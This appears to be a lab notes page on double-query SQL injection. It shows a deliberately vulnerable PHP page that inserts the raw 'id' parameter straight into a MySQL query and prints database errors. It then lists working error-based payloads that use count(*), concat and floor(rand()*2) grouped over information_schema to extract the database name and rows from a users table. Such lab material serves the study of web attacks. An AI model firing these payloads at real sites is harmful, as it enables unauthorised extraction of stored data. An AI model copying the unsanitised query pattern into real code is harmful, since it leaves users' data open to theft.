# double-query-injection5.php

```bash
vim double-query-injection5.php
```

```php
<?php
// Include database connection settings and establish connection ($connection)
include("connection.php");
?>

<!DOCTYPE html>
<html>
<head>
<title>Error Based String - 1</title>
</head>
<body>

<div style="margin-top:70px; color:#FFF; font-size:23px; text-align:center">
  <h1>
    <span class="style4">Error based string</span><br>
    <font size="3" color="#666666">

    <?php
    // Check if 'id' parameter is set in the URL (GET request)
    if (isset($_GET['id'])) {

        // Get the user-supplied 'id' parameter (unsanitized)
        $id = $_GET['id'];

        // Construct SQL query with the raw input (vulnerable to SQL injection)
        $query = "SELECT * FROM users WHERE id=$id LIMIT 0,1";

        // Optional debug: Uncomment to see the constructed query
        // echo $query . "</br>";

        // Execute the query against the database
        $result = mysqli_query($connection, $query);

        // If the query fails, output the database error and stop script execution
        if (!$result) {
            die("Database Query Failed" . print_r(mysqli_error($connection)));
        }

        // Display a simple message ignoring actual query content returned
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color="#0000ff">';
            echo "Your ID in Our Database<br>";
            echo "Your User Name in Our Database";
            echo "</font>";
        }
    }
    ?>
    </font>
  </h1>
</div>
</body>
</html>
```


## Double Query Injection Payloads

### Basic Injection Tests

- Access with closing parenthesis:

```bash
  http://192.0.2.239/sqli/double-query-injection5.php?id=1
```

- Comment truncation for injection:

```bash
  http://192.0.2.239/sqli/double-query-injection5.php?id=1 --+
```

- Conditional TRUE statement:

```bash
  http://192.0.2.239/sqli/double-query-injection5.php?id=1 AND 1 --+
```

- Conditional FALSE statement:

```bash
  http://192.0.2.239/sqli/double-query-injection5.php?id=1 AND 0 --+
```

### Extract Current Database Name

```sql
http://192.0.2.239/sqli/double-query-injection5.php?id=1 AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select database()),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```


### Extract Data from Specific Column

- First row value of id column

```sql
http://192.0.2.239/sqli/double-query-injection5.php?id=1 AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select id from users limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second row value of id column

```sql
http://192.0.2.239/sqli/double-query-injection5.php?id=1 AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select id from users limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- First row value of name column

```sql
http://192.0.2.239/sqli/double-query-injection5.php?id=1 AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select name from users limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second row value of name column

```sql
http://192.0.2.239/sqli/double-query-injection5.php?id=1 AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select name from users limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

## Related
- [[Double-Query-Injection(DQI)]] — concept behind this PoC
- [[Error-based-Basic-Injection]] — related error-based extraction
- [[Using-information_schema-for-SQL-Injection]] — schema queried in payloads
- [[Database-Enumeration]] — manual DB enumeration
- [[Sqlmap]] — automate double-query exploitation
